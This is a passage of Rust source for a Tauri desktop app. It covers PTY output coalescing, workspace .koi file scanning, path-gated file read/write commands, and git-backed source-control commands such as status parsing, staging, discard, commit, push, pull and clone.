                        *is_paused = false;
                        break;
                    }
                    let (guard, _timed_out) = cv
                        .wait_timeout(is_paused, deadline - now)
                        .unwrap_or_else(|e| e.into_inner());
                    is_paused = guard;
                }
            }
            match reader.read(&mut buf) {
                Ok(0) => break, // EOF: the shell closed its end of the PTY
                Ok(n) => {
                    if tx.send(buf[..n].to_vec()).is_err() {
                        break; // the coalescer is gone — nothing left to feed
                    }
                }
                Err(_) => break, // a read error means the PTY is gone; treat it as EOF
            }
        }
        // Dropping `tx` here disconnects the channel, ending the coalescer's loop.
    });

    // Coalescer thread: channel → coalesced `pty://data`, then the one-shot exit handling.
    std::thread::spawn(move || {
        let mut carry: Vec<u8> = Vec::new();
        let mut coalescer = Coalescer::new(PTY_FLUSH_BYTES);
        loop {
            // Block indefinitely while nothing is buffered (no idle spin), but arm the time-window
            // deadline once we hold output so a quiet producer still gets flushed within
            // [`PTY_FLUSH_WINDOW`]. An incomplete multibyte tail in `carry` isn't decodable yet, so it
            // never counts as "buffered" here — it waits in `carry` for its continuation or EOF.
            let received = if coalescer.is_empty() {
                rx.recv().map_err(|_| ()) // Err(()) == the reader dropped its sender (EOF)
            } else {
                match rx.recv_timeout(PTY_FLUSH_WINDOW) {
                    Ok(bytes) => Ok(bytes),
                    Err(mpsc::RecvTimeoutError::Timeout) => {
                        if let Some(flush) = coalescer.take() {
                            let _ = app.emit("pty://data", flush);
                        }
                        continue;
                    }
                    Err(mpsc::RecvTimeoutError::Disconnected) => Err(()),
                }
            };
            match received {
                Ok(bytes) => {
                    carry.extend_from_slice(&bytes);
                    while let Some(chunk) = take_decodable(&mut carry) {
                        if let Some(flush) = coalescer.push(&chunk) {
                            let _ = app.emit("pty://data", flush);
                        }
                    }
                }
                Err(()) => break, // the reader hit EOF
            }
        }

        // EOF: flush the coalesced remainder, then any trailing undecodable bytes (lossily) so nothing
        // the shell wrote before closing is dropped. Order matters — the coalescer holds text that
        // precedes the partial tail in `carry`.
        if let Some(flush) = coalescer.take() {
            let _ = app.emit("pty://data", flush);
        }
        if !carry.is_empty() {
            let _ = app.emit("pty://data", String::from_utf8_lossy(&carry).into_owned());
        }

        // Recover the exit code and announce it once. Take the dead child and clear the managed
        // handles so a later `pty_start` is a clean fresh start — atomically, so a `pty_start` that
        // raced this teardown can't have its fresh handles clobbered (#810). The child is reaped
        // after the handles are cleared (outside the lock) to keep the critical section tight.
        let state = app.state::<PtyState>();
        let reaped = take_pty_child_and_clear_handles(&state.child, &state.writer, &state.master);
        let code = if shutting_down.load(Ordering::SeqCst) {
            // Intentional stop: `pty_stop` already took and killed the child, so there is nothing to
            // reap — report a clean exit.
            0i32
        } else {
            // Natural exit: wait the child for its real status (defaulting to 0 if it was already
            // reaped or the wait fails).
            reaped
                .and_then(|mut child| child.wait().ok())
                .map(|status| status.exit_code() as i32)
                .unwrap_or(0)
        };
        let _ = app.emit("pty://exit", code);
    });
}

// --- workspace filesystem (open-folder directory mode) ----------------------

/// One `.koi` file discovered under a user-picked workspace folder. JSON keys are
/// camelCased (`path` / `name` / `relPath`) for the frontend tree.
#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
struct KoiFile {
    /// Absolute path to the file.
    path: String,
    /// File name (last path component).
    name: String,
    /// Path relative to the picked folder, forward-slashed for stable tree keys.
    rel_path: String,
}

/// True if `path` lies under a directory the workspace scan must skip: a build
/// output (`bin`/`obj`), a git dir, or `node_modules`. Only segments BELOW the
/// opened `root` are considered — so a workspace whose own path happens to sit
/// under e.g. a `bin/` ancestor is still scanned (matching the browser backend
/// and the server's relative-path `ScanWorkspace` filter). `node_modules` is
/// skipped to stay consistent with the browser explorer.
fn is_skipped_path(path: &std::path::Path, root: &std::path::Path) -> bool {
    let rel = path.strip_prefix(root).unwrap_or(path);
    rel.components().any(|c| {
        matches!(
            c.as_os_str().to_str(),
            Some("bin") | Some("obj") | Some(".git") | Some("node_modules")
        )
    })
}

/// Recursively collect every `.koi` file (case-insensitive extension) under `dir`,
/// skipping `bin`/`obj`/`.git` subtrees. Results are sorted by `rel_path` for a
/// stable tree order. Returns `Err` if the root directory cannot be read.
#[tauri::command]
fn list_koi_files(dir: String) -> Result<Vec<KoiFile>, String> {
    roots::require_opened(&dir)?;
    let root = std::path::Path::new(&dir);
    let mut out: Vec<KoiFile> = Vec::new();
    // Explicit stack to avoid recursion-depth limits and a walkdir dependency.
    let mut stack: Vec<std::path::PathBuf> = vec![root.to_path_buf()];

    while let Some(current) = stack.pop() {
        let entries = std::fs::read_dir(&current)
            .map_err(|e| format!("failed to read directory {}: {e}", current.display()))?;
        for entry in entries {
            let entry = entry.map_err(|e| e.to_string())?;
            let path = entry.path();
            let file_type = entry.file_type().map_err(|e| e.to_string())?;
            if is_skipped_path(&path, root) {
                continue;
            }
            if file_type.is_dir() {
                stack.push(path);
            } else if file_type.is_file() && is_koi_file(&path) {
                let name = path
                    .file_name()
                    .and_then(|n| n.to_str())
                    .unwrap_or_default()
                    .to_string();
                let rel = path
                    .strip_prefix(root)
                    .unwrap_or(&path)
                    .to_string_lossy()
                    .replace('\\', "/");
                out.push(KoiFile {
                    path: path.to_string_lossy().into_owned(),
                    name,
                    rel_path: rel,
                });
            }
        }
    }

    out.sort_by(|a, b| a.rel_path.cmp(&b.rel_path));
    Ok(out)
}

/// Read a file's contents as UTF-8 text. `path` must lie under an opened root or be a path the user
/// just picked in the host's save dialog (#2076). Errors are surfaced as strings.
#[tauri::command]
fn read_text_file(path: String) -> Result<String, String> {
    let target = roots::resolve_file_arg(&path)?;
    std::fs::read_to_string(target).map_err(|e| format!("failed to read {path}: {e}"))
}

/// Write `contents` to `path`, replacing any existing file. Same path gate as [`read_text_file`].
#[tauri::command]
fn write_text_file(path: String, contents: String) -> Result<(), String> {
    let target = roots::resolve_file_arg(&path)?;
    std::fs::write(target, contents).map_err(|e| format!("failed to write {path}: {e}"))
}

/// Run `git -C <dir> <args...>` and return its stdout, for the inspector's per-element change
/// history (issue #150). The frontend builds the full `log -L <start>,<end>:<file>` argument vector
/// (see `gitHistory.ts`), so this command is a thin, read-only exec wrapper — it refuses anything but
/// `git log`. Failures (git not installed, `dir` is not a repository, the file is untracked) surface
/// as `Err(String)`; the caller turns any error into a hidden "Change history" section.
#[tauri::command]
fn git_log_for_range(dir: String, args: Vec<String>) -> Result<String, String> {
    // Defence in depth: only the read-only `git log` invocation the UI builds is ever permitted.
    if args.first().map(String::as_str) != Some("log") {
        return Err("unsupported git operation".to_string());
    }
    roots::require_opened(&dir)?;
    let output = Command::new("git")
        .arg("-C")
        .arg(&dir)
        .args(&args)
        .output()
        .map_err(|e| format!("git-unavailable: {e}"))?;
    if !output.status.success() {
        return Err(String::from_utf8_lossy(&output.stderr).trim().to_string());
    }
    Ok(String::from_utf8_lossy(&output.stdout).into_owned())
}

// --- source control (git) ---------------------------------------------------
//
// The Source Control panel (issue #272) drives these from the Tauri `Platform`. Each is a thin,
// per-invocation `git -C <dir> …` shell-out (no long-lived state), mirroring `git_log_for_range`'s
// exec pattern: a spawn failure (git missing) becomes `Err("git-unavailable: …")`, and a non-zero
// exit (dir not a work tree, bad ref, nothing to commit) returns the trimmed stderr. The structs
// serialize to the exact camelCase the TS `Platform` git types expect.

/// One path reported by `git status`, modeled per (file, area): a file changed in BOTH the index
/// and the working tree is emitted TWICE — once `staged: true`, once `staged: false` — so the panel
/// groups Staged Changes / Changes by the flag alone. `status` is one of the TS literals
/// (`modified`/`added`/`deleted`/`renamed`/`copied`/`untracked`/`conflicted`).
#[derive(serde::Serialize, Debug)]
#[serde(rename_all = "camelCase")]
struct GitFile {
    /// Path relative to the repo, forward-slashed (git already reports it that way).
    rel_path: String,
    /// True for an index (staged) entry; false for a worktree change or an untracked file.
    staged: bool,
    /// The kind of change for this (file, area).
    status: String,
}

/// Upstream-tracking state for the current branch: the tracked ref plus how far local has diverged —
/// the TS `GitUpstream`. `ref` is a Rust keyword, so the field is `r#ref` renamed on serialization.
#[derive(serde::Serialize, Debug)]
struct GitUpstream {
    /// The upstream ref name, e.g. `origin/main` (git's `# branch.upstream` header value).
    #[serde(rename = "ref")]
    r#ref: String,
    /// Commits the local branch is AHEAD of its upstream (unpushed).
    ahead: i64,
    /// Commits the local branch is BEHIND its upstream (unpulled).
    behind: i64,
}

/// A snapshot of `git status` for a workspace folder: the current branch plus its changed paths.
/// `branch` and `files` are already camelCase, so no field rename is needed.
#[derive(serde::Serialize)]
struct GitStatus {
    /// The current branch name, or `(detached)` for a detached HEAD (git's own header value).
    branch: String,
    /// Every changed path — staged, unstaged, and untracked entries (see [`GitFile`]).
    files: Vec<GitFile>,
    /// Upstream-tracking counts for `branch`, or `None` (TS `null`) when it has no upstream —
    /// a detached HEAD, a fresh local branch, or a repo with no remote.
    upstream: Option<GitUpstream>,
}

/// One commit in `git log`, newest first. Fields are single words, already the camelCase the TS
/// `GitLogEntry` expects.
#[derive(serde::Serialize)]
struct GitLogEntry {
    /// The full 40-char commit SHA.
    sha: String,
    /// The author name.
    author: String,
    /// The author date as a strict ISO-8601 string (`%aI`).
    date: String,
    /// The commit subject line (`%s`).
    message: String,
}

/// Per-(file, area) line churn from `git diff --numstat`, keyed like [`GitFile`] by (relPath, staged).
/// `added`/`removed` are `None` for a binary file (git prints `-`), serializing to TS `null` so the
/// panel shows the neutral placeholder instead of a bogus number.
#[derive(serde::Serialize, Debug)]
#[serde(rename_all = "camelCase")]
struct GitNumstatEntry {
    /// Path relative to the repo, forward-slashed (git already reports it that way); for a rename this
    /// is the NEW path, so it joins the entry `git_status` reports.
    rel_path: String,
    /// True for a staged (`--cached`, index vs HEAD) count; false for a worktree (vs index) count.
    staged: bool,
    /// Added line count, or `None` for a binary file.
    added: Option<u64>,
    /// Removed line count, or `None` for a binary file.
    removed: Option<u64>,
}

/// Run `git -C <dir> <args…>` and return its stdout, or an `Err` shaped like `git_log_for_range`:
/// a spawn failure (git not installed) → `git-unavailable: …`; a non-zero exit → the trimmed
/// stderr. The thin core every source-control command shares. `GIT_TERMINAL_PROMPT=0` makes a
/// network command that would ask for credentials (push/clone against an authed remote) FAIL FAST
/// with a surfaced `Err` instead of hanging forever on a prompt no terminal will ever answer.
fn run_git(dir: &str, args: &[&str]) -> Result<String, String> {
    // Every source-control command funnels through here with a webview-supplied `dir` (#2058).
    roots::require_opened(dir)?;
    let output = Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(args)
        .env("GIT_TERMINAL_PROMPT", "0")
        .output()
        .map_err(|e| format!("git-unavailable: {e}"))?;
    if !output.status.success() {
        return Err(String::from_utf8_lossy(&output.stderr).trim().to_string());
    }
    Ok(String::from_utf8_lossy(&output.stdout).into_owned())
}

/// Map a porcelain-v2 status letter to the TS `GitFile.status` literal. Unknown/typechange (`T`)
/// degrades to `modified` so the value always stays within the TS union.
fn git_status_letter(c: char) -> String {
    match c {
        'A' => "added",
        'D' => "deleted",
        'R' => "renamed",
        'C' => "copied",
        _ => "modified", // 'M', 'T' (typechange) and any future letter
    }
    .to_string()
}

/// Expand a porcelain-v2 `<XY>` field for `path` into GitFiles: an index (staged) entry when X is
/// not `.`, and a worktree (unstaged) entry when Y is not `.` — so a both-areas file yields two.
fn push_xy_files(files: &mut Vec<GitFile>, xy: &str, path: &str) {
    let mut chars = xy.chars();
    let x = chars.next().unwrap_or('.');
    let y = chars.next().unwrap_or('.');
    if x != '.' {
        files.push(GitFile {
            rel_path: path.to_string(),
            staged: true,
            status: git_status_letter(x),
        });
    }
    if y != '.' {
        files.push(GitFile {
            rel_path: path.to_string(),
            staged: false,
            status: git_status_letter(y),
        });
    }
}

/// Parse the porcelain-v2 `# branch.ab` payload (`+<ahead> -<behind>`) into `(ahead, behind)` counts.
/// `None` on any unexpected shape so a malformed header degrades to "no upstream data" rather than a
/// bogus 0/0 readout.
fn parse_branch_ab(rest: &str) -> Option<(i64, i64)> {
    let mut parts = rest.split_whitespace();
    let ahead = parts.next()?.strip_prefix('+')?.parse().ok()?;
    let behind = parts.next()?.strip_prefix('-')?.parse().ok()?;
    Some((ahead, behind))
}

/// `git status` for the open folder: the current branch plus every changed path. Parses
/// `--porcelain=v2 -b -z` — NUL-terminated records, so every path is printed **verbatim** (never
/// C-quoted, regardless of `core.quotePath` or non-ASCII/quote/backslash bytes in the name) and the
/// output tokenizes with a plain `split('\0')`. The branch comes from the `# branch.head` header; the
/// upstream ref + ahead/behind counts from `# branch.upstream` / `# branch.ab` (both emitted only when
/// the branch tracks an upstream — `upstream` needs BOTH, so a gone upstream ref with no computable
/// counts stays `None`); `1 <XY> …` ordinary entries (staged when X≠`.`, unstaged when Y≠`.`, so a
/// both-areas file appears twice); `2 …` renames/copies (the entry token's last field is the new path,
/// verbatim; with `-z` there is no tab — the original path has its own following NUL token, which is
/// consumed and discarded here); `? …` untracked; `u …` unmerged → `conflicted`. `Err` when `dir` is not
/// a work tree.
#[tauri::command]
fn git_status(dir: String) -> Result<GitStatus, String> {
    let out = run_git(&dir, &["status", "--porcelain=v2", "-b", "-z"])?;
    let mut branch = String::new();
    let mut upstream_ref: Option<String> = None;
    let mut ahead_behind: Option<(i64, i64)> = None;
    let mut files: Vec<GitFile> = Vec::new();

    let mut tokens = out.split('\0').filter(|t| !t.is_empty());
    while let Some(token) = tokens.next() {
        if let Some(rest) = token.strip_prefix("# branch.head ") {
            branch = rest.trim().to_string();
        } else if let Some(rest) = token.strip_prefix("# branch.upstream ") {
            upstream_ref = Some(rest.trim().to_string());
        } else if let Some(rest) = token.strip_prefix("# branch.ab ") {
            ahead_behind = parse_branch_ab(rest);
        } else if let Some(rest) = token.strip_prefix("? ") {
            files.push(GitFile {
                rel_path: rest.to_string(),
                staged: false,
                status: "untracked".to_string(),
            });
        } else if let Some(rest) = token.strip_prefix("1 ") {
            // <XY> <sub> <mH> <mI> <mW> <hH> <hI> <path>  (8 fields; -z prints the path verbatim,
            // spaces included, with no trailing separator to strip).
            let mut fields = rest.splitn(8, ' ');
            let xy = fields.next().unwrap_or("..");
            if let Some(path) = fields.nth(6) {
                push_xy_files(&mut files, xy, path);
            }
        } else if let Some(rest) = token.strip_prefix("2 ") {
            // <XY> <sub> <mH> <mI> <mW> <hH> <hI> <Xscore> <path>  (9 fields). The original path is
            // NOT part of this token under -z — it is the next NUL-separated token, consumed below so
            // it isn't misparsed as its own record.
            let mut fields = rest.splitn(9, ' ');
            let xy = fields.next().unwrap_or("..");
            if let Some(path) = fields.nth(7) {
                push_xy_files(&mut files, xy, path);
            }
            tokens.next(); // discard the orig-path token
        } else if let Some(rest) = token.strip_prefix("u ") {
            // Unmerged: <XY> <sub> <m1> <m2> <m3> <mW> <h1> <h2> <h3> <path>  (10 fields).
            let mut fields = rest.splitn(10, ' ');
            if let Some(path) = fields.nth(9) {
                files.push(GitFile {
                    rel_path: path.to_string(),
                    staged: false,
                    status: "conflicted".to_string(),
                });
            }
        }
    }

    // Surface upstream data only when git reported BOTH the ref and computable counts, so a gone
    // upstream (ref present, no `# branch.ab`) reads as "no upstream" rather than a fake 0/0.
    let upstream = upstream_ref
        .zip(ahead_behind)
        .map(|(r, (ahead, behind))| GitUpstream {
            r#ref: r,
            ahead,
            behind,
        });

    Ok(GitStatus {
        branch,
        files,
        upstream,
    })
}

/// The unified diff for one path: the worktree diff, or the staged (`--cached`) diff when `staged`.
/// Returns git's stdout verbatim — empty when there is no change in the requested area.
#[tauri::command]
fn git_diff(dir: String, rel_path: String, staged: bool) -> Result<String, String> {
    let mut args: Vec<&str> = vec!["diff"];
    if staged {
        args.push("--cached");
    }
    args.push("--");
    args.push(&rel_path);
    run_git(&dir, &args)
}

/// Resolve a `--numstat` path column to the changed file's path. A rename is printed as
/// `old => new` — or the brace form `pre{old => new}post` when the paths share a prefix/suffix —
/// so map it to the NEW path (what `git_status` reports); a plain path passes through unchanged.
fn numstat_new_path(raw: &str) -> String {
    // Brace rename form: `pre{old => new}post` → `pre` + `new` + `post`. Only when the braces actually
    // wrap a ` => ` rename — a filename that merely CONTAINS braces must pass through untouched.
    if let Some(open) = raw.find('{') {
        if let Some(close) = raw[open..].find('}').map(|i| open + i) {
            if let Some((_, new)) = raw[open + 1..close].split_once(" => ") {
                let pre = &raw[..open];
                let post = &raw[close + 1..];
                // An empty new segment can leave a doubled slash (e.g. `dir/{old => }file`); collapse it.
                return format!("{pre}{new}{post}").replace("//", "/");
            }
        }
    }
    // Simple form: `old => new` → `new`; a plain path passes through unchanged.
    match raw.split_once(" => ") {
        Some((_, new)) => new.to_string(),
        None => raw.to_string(),
    }
}

/// Parse one area's `git diff --numstat` output (`<added>\t<removed>\t<path>` per line; `-`/`-` for a
/// binary file) into [`GitNumstatEntry`]s tagged with `staged`, appending to `entries`.
fn parse_numstat(out: &str, staged: bool, entries: &mut Vec<GitNumstatEntry>) {
    for line in out.lines() {
        // splitn(3) keeps a path with embedded tabs intact in the third field.
        let mut fields = line.splitn(3, '\t');
        let (Some(added), Some(removed), Some(path)) =
            (fields.next(), fields.next(), fields.next())
        else {
            continue;
        };
        entries.push(GitNumstatEntry {
            rel_path: numstat_new_path(path),
            staged,
            // A non-numeric field is git's binary `-`, which parses to `None`.
            added: added.parse::<u64>().ok(),
            removed: removed.parse::<u64>().ok(),
        });
    }
}

/// Per-file `+n/−n` line counts for the whole working tree: the worktree area (`git diff --numstat`)
/// plus the staged area (`git diff --cached --numstat`) in ONE bounded pair of runs — independent of
/// file count. One entry per (path, area); binary files carry `None` counts. `Err` when `dir` is not
/// a work tree (same as the other read commands).
#[tauri::command]
fn git_numstat(dir: String) -> Result<Vec<GitNumstatEntry>, String> {
    let mut entries: Vec<GitNumstatEntry> = Vec::new();
    parse_numstat(&run_git(&dir, &["diff", "--numstat"])?, false, &mut entries);
    parse_numstat(
        &run_git(&dir, &["diff", "--cached", "--numstat"])?,
        true,
        &mut entries,
    );
    Ok(entries)
}

/// Stage paths (`git add -- <paths…>`): move worktree/untracked changes into the index.
#[tauri::command]
fn git_stage(dir: String, rel_paths: Vec<String>) -> Result<(), String> {
    let mut args: Vec<&str> = vec!["add", "--"];
    args.extend(rel_paths.iter().map(String::as_str));
    run_git(&dir, &args).map(|_| ())
}

/// Unstage paths (`git reset -- <paths…>`): reset the index entries back to HEAD, leaving the
/// worktree untouched — the inverse of [`git_stage`].
#[tauri::command]
fn git_unstage(dir: String, rel_paths: Vec<String>) -> Result<(), String> {
    let mut args: Vec<&str> = vec!["reset", "--quiet", "--"];
    args.extend(rel_paths.iter().map(String::as_str));
    run_git(&dir, &args).map(|_| ())
}

/// Discard the working-tree changes of the given paths — DESTRUCTIVE and unrecoverable, which is why
/// the TS caller (the Source Control panel) always confirms with the user first. Each `tracked_paths`
/// entry is REVERTED to its index state (`git restore --worktree -- <paths…>` — so a partially-staged
/// file keeps its staged copy) and each `untracked_paths` entry is DELETED from disk. The CALLER
/// supplies the tracked/untracked split — the panel already knows each row's status, and deriving the
/// split here via `git ls-files` both wasted a subprocess and SILENTLY no-opped on a C-quoted
/// (non-ASCII) filename: ls-files quotes such a path, the quoted output never matches the raw
/// pathspec, the file lands in the clean bucket, and `clean -f` skips tracked files while exiting 0 —
/// so the discard did nothing and reported success.
///
/// `untracked_paths` is further partitioned on a trailing `/`, the marker `git status --porcelain=v2`
/// uses for an entirely-untracked directory it collapsed into one row: plain files clean via
/// `git clean -f -- <files…>`, directory rows via `git clean -fd -- <dirs…>`. Scoping `-d` to only
/// the rows the caller explicitly named as directories keeps least-privilege intent explicit in the
/// command itself, even though git's pathspec matching already makes `-d` "irrelevant" once an
/// explicit pathspec is given (see `git help clean`) — a plain file discard never gains
/// directory-removal capability it doesn't need. Embedded git repositories (a directory with its own
/// `.git`) remain protected by git's own default, since `-ff` is never passed. Every clean/restore
/// call is always scoped by an explicit `--` pathspec, only runs when its bucket is non-empty, and an
/// entirely-empty call is a no-op up front — so a discard can never touch a path the caller didn't
/// name. `Err` (git's trimmed stderr) when any step fails.
#[tauri::command]
fn git_discard(
    dir: String,
    tracked_paths: Vec<String>,
    untracked_paths: Vec<String>,
) -> Result<(), String> {
    if tracked_paths.is_empty() && untracked_paths.is_empty() {
        return Ok(()); // never run an unscoped restore/clean
    }

    if !tracked_paths.is_empty() {
        let mut args: Vec<&str> = vec!["restore", "--worktree", "--"];
        args.extend(tracked_paths.iter().map(String::as_str));
        run_git(&dir, &args)?;
    }
    if !untracked_paths.is_empty() {
        let (dirs, files): (Vec<&str>, Vec<&str>) = untracked_paths
            .iter()
            .map(String::as_str)
            .partition(|p| p.ends_with('/'));
        if !files.is_empty() {
            let mut args: Vec<&str> = vec!["clean", "-f", "--"];
            args.extend(files);
            run_git(&dir, &args)?;
        }
        if !dirs.is_empty() {
            let mut args: Vec<&str> = vec!["clean", "-fd", "--"];
            args.extend(dirs);
            run_git(&dir, &args)?;
        }
    }
    Ok(())
}

/// Commit the staged area with `message` (`git commit -m`). `Err` (with git's stderr) when there is
/// nothing staged or the identity is unset.
///
/// `amend` (defaulting to `false` when omitted, so every existing caller behaves identically)
/// rewrites the tip commit instead of creating a new one (`git commit --amend`): a non-empty
/// `message` replaces the tip's message (`-m <message>`), while an EMPTY `message` reuses the
/// previous one unchanged (`--no-edit`) — the amend still picks up whatever is newly staged.
#[tauri::command]
fn git_commit(dir: String, message: String, amend: Option<bool>) -> Result<(), String> {
    if amend.unwrap_or(false) {
        if message.is_empty() {
            run_git(&dir, &["commit", "--amend", "--no-edit"]).map(|_| ())
        } else {
            run_git(&dir, &["commit", "--amend", "-m", &message]).map(|_| ())
        }
    } else {
        run_git(&dir, &["commit", "-m", &message]).map(|_| ())
    }
}

/// Push the current branch to its configured upstream (a bare `git push`). The panel offers push
/// only when [`git_status`] reported an upstream, which is exactly what a bare push targets. `Err`
/// (git's trimmed stderr) when there is no upstream or git refuses — non-fast-forward, auth, offline.
/// `(async)` moves this network-bound command onto a background thread (Tauri's sync thread pool),
/// so a slow or unreachable remote can never freeze the webview's main thread.
///
/// `set_upstream` (defaulting to `false` when omitted, so every existing caller behaves
/// identically) is the "publish branch" case: instead of a bare push, it sets the tracking ref
/// (`git push -u <remote> <current-branch>`), which succeeds even when the branch has no upstream
/// yet and sets the tracking ref so subsequent status/push calls see it. The remote is resolved by
/// [`resolve_publish_remote`] rather than hardcoded to `origin` (code review, #1401 — a repo whose
/// only remote is named something else, e.g. opened via "Open Folder" rather than Studio's own
/// clone, used to fail to publish even though a valid remote was configured). `Err` when HEAD is
/// detached (`rev-parse --abbrev-ref HEAD` returns the literal `"HEAD"`, not a real branch) — a
/// clear message instead of a confusing raw git error from the doomed push attempt.
#[tauri::command(async)]
fn git_push(dir: String, set_upstream: Option<bool>) -> Result<(), String> {
    if set_upstream.unwrap_or(false) {
        let branch = run_git(&dir, &["rev-parse", "--abbrev-ref", "HEAD"])?
            .trim()
            .to_string();
        if branch == "HEAD" {
            return Err(
                "cannot publish from a detached HEAD — checkout a branch first".to_string(),
            );
        }
        let remote = resolve_publish_remote(&dir)?;
        run_git(&dir, &["push", "-u", &remote, &branch]).map(|_| ())
    } else {
        run_git(&dir, &["push"]).map(|_| ())
    }
}

/// Pick the remote `git_push`'s "publish branch" (`set_upstream`) push should target: `origin`
/// when it's among the repo's configured remotes (preserves the original hardcoded behavior for
/// the common case — a Studio-created clone always names its remote `origin`), the sole
/// configured remote when there's exactly one and it isn't named `origin` (e.g. a folder opened
/// via "Open Folder" whose clone used a different remote name), or a clear `Err` when picking one
/// would be a guess: zero remotes configured, or multiple remotes with none named `origin`.
fn resolve_publish_remote(dir: &str) -> Result<String, String> {
    let out = run_git(dir, &["remote"])?;
    let remotes: Vec<&str> = out
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty())
        .collect();
    if remotes.contains(&"origin") {
        return Ok("origin".to_string());
    }
    match remotes.len() {
        0 => Err("no remote configured — add one before publishing".to_string()),
        1 => Ok(remotes[0].to_string()),
        _ => Err(
            "multiple remotes configured; publish only supports the 'origin' remote today"
                .to_string(),
        ),
    }
}

/// Fetch updates from the default remote (a bare `git fetch`) — refreshes the remote-tracking
/// refs (e.g. `origin/main`) so [`git_status`]'s ahead/behind counts stay current, WITHOUT ever
/// touching the checked-out branch or worktree. `Err` (git's trimmed stderr) when there is no
/// remote configured or git refuses — auth, offline. `(async)` moves this network-bound command
/// onto a background thread (Tauri's sync thread pool), so a slow or unreachable remote can never
/// freeze the webview's main thread.
#[tauri::command(async)]
fn git_fetch(dir: String) -> Result<(), String> {
    run_git(&dir, &["fetch"]).map(|_| ())
}

/// Pull the current branch's upstream with a fast-forward-only merge (`git pull --ff-only`):
/// fetches, then advances the checked-out branch only when it can be done without fabricating a
/// merge commit. `Err` (git's trimmed stderr) when there is no upstream, the histories have
/// diverged (a real merge/rebase would be needed), or git refuses — auth, offline — so the panel
/// surfaces the message instead of silently attempting a merge the user never asked for.
/// `(async)` moves this network-bound command onto a background thread (Tauri's sync thread
/// pool), so a slow or unreachable remote can never freeze the webview's main thread.
#[tauri::command(async)]
fn git_pull(dir: String) -> Result<(), String> {
    run_git(&dir, &["pull", "--ff-only"]).map(|_| ())
}

/// Revert the commit `sha` (`git revert --no-edit <sha>`), recording a new commit that undoes it.
/// A revert is a FORWARD commit — it never rewrites history — so it is safe on a shared branch.
/// `--no-edit` keeps it non-interactive (git's default `Revert "<subject>"` message). `Err` (git's
/// stderr) on a dirty working tree, a revert conflict, or a merge commit that needs an explicit `-m`
/// parent — surfaced to the caller (the launcher shows the message), never swallowed.
#[tauri::command]
fn git_revert(dir: String, sha: String) -> Result<(), String> {
    run_git(&dir, &["revert", "--no-edit", &sha]).map(|_| ())
}

/// Initialize a new git repository in `dir` (`git init`). Resolves once `dir` is a work tree;
/// idempotent — re-running on an existing repo still succeeds (git's own behavior). `Err` (git's
/// stderr) when git is missing or the path can't be initialized.
#[tauri::command]
fn git_init(dir: String) -> Result<(), String> {
    run_git(&dir, &["init"]).map(|_| ())
}

/// The local branch names (`git branch --format=%(refname:short)`), one per entry.
#[tauri::command]
fn git_branches(dir: String) -> Result<Vec<String>, String> {
    let out = run_git(&dir, &["branch", "--format=%(refname:short)"])?;
    Ok(out
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty())
        .map(str::to_string)
        .collect())
}

/// Switch the working tree to `branch` (`git checkout`). `Err` (git's stderr) when the branch is
/// unknown or the switch is blocked by local changes.
#[tauri::command]
fn git_checkout(dir: String, branch: String) -> Result<(), String> {
    run_git(&dir, &["checkout", &branch]).map(|_| ())
}

/// `git log` newest first, optionally scoped to `rel_path`. Uses a US-delimited
/// (`%H\x1f%an\x1f%aI\x1f%s`) one-record-per-line format so an author name or subject containing
/// spaces/colons can't corrupt the split. Capped at the most recent `LOG_MAX_COUNT` commits: the
/// Source Control panel renders only a short recent-commit list, so streaming a long history over IPC
/// on every status refresh would be pure waste. `Err` on a non-repo dir or an unborn branch (no commits).
#[tauri::command]
fn git_log(dir: String, rel_path: Option<String>) -> Result<Vec<GitLogEntry>, String> {
    /// Comfortably above what the panel shows, while bounding the IPC payload on a long-history repo.
    const LOG_MAX_COUNT: &str = "--max-count=50";
    let mut args: Vec<&str> = vec![
        "log",
        LOG_MAX_COUNT,
        "--pretty=format:%H%x1f%an%x1f%aI%x1f%s",
    ];
    if let Some(ref p) = rel_path {
        args.push("--");
        args.push(p.as_str());
    }
    let out = run_git(&dir, &args)?;

    let mut entries: Vec<GitLogEntry> = Vec::new();
    for line in out.lines() {
        if line.is_empty() {
            continue;
        }
        let mut parts = line.split('\u{1f}');
        entries.push(GitLogEntry {
            sha: parts.next().unwrap_or("").to_string(),
            author: parts.next().unwrap_or("").to_string(),
            date: parts.next().unwrap_or("").to_string(),
            message: parts.next().unwrap_or("").to_string(),
        });
    }
    Ok(entries)
}

/// Clone the repository at `url` into `parent_dir` (`git clone <url> <dest>` run inside
/// `parent_dir`), returning the absolute path of the created directory. `dir_name` names the
/// destination folder when given — it must be a single path segment (non-empty, no `/`, `\`, or
/// `..`) so the clone can never escape `parent_dir`; otherwise the name is derived from the url's
/// last path segment with a trailing `.git` stripped (`…/repo.git` and `git@h:o/repo.git` → `repo`).
/// `Err` (git's stderr) when the url is unreachable, and `Err` up front when `dir_name` — or the
/// derived name — is unusable. `(async)` moves this network-bound command onto a background thread
/// (Tauri's sync thread pool), so a slow clone can never freeze the webview's main thread.
#[tauri::command(async)]
fn git_clone(url: String, parent_dir: String, dir_name: Option<String>) -> Result<String, String> {
    let dest_name = clone_dest_name(&url, dir_name.as_deref())?;

    // `--` terminates option parsing so a url or dest whose first char is `-` (e.g. a repo named `-x`)
    // is treated as a positional argument, not a git flag.
    run_git(&parent_dir, &["clone", "--", &url, &dest_name])?;

    Ok(std::path::Path::new(&parent_dir)
        .join(&dest_name)
        .to_string_lossy()
        .into_owned())
}

/// Resolve the destination folder name for a clone: the caller-supplied `dir_name`, else the url's last
/// path segment — split on `/` (paths/URLs), `\` (a Windows local-path clone SOURCE, e.g.
/// `C:\repos\app`) and `:` (scp-like `git@host:owner/repo.git`) — with a trailing `.git` stripped.
/// Validated to a single non-empty segment with no separators and no `..`, so a clone can never escape
/// `parent_dir` (a url ending in `/..` would otherwise derive `".."` and target the grandparent).
fn clone_dest_name(url: &str, dir_name: Option<&str>) -> Result<String, String> {
    let dest = match dir_name {
        Some(name) => name.to_string(),
        None => {
            let last = url
                .trim_end_matches(['/', '\\'])
                .rsplit(['/', '\\', ':'])
                .next()
                .unwrap_or("");
            last.strip_suffix(".git").unwrap_or(last).to_string()
        }
    };
    if dest.is_empty() || dest.contains('/') || dest.contains('\\') || dest.contains("..") {
        return Err(format!("invalid clone directory name: {dest:?}"));
    }
    Ok(dest)
}

// --- workspace explorer tree + mutations ------------------------------------

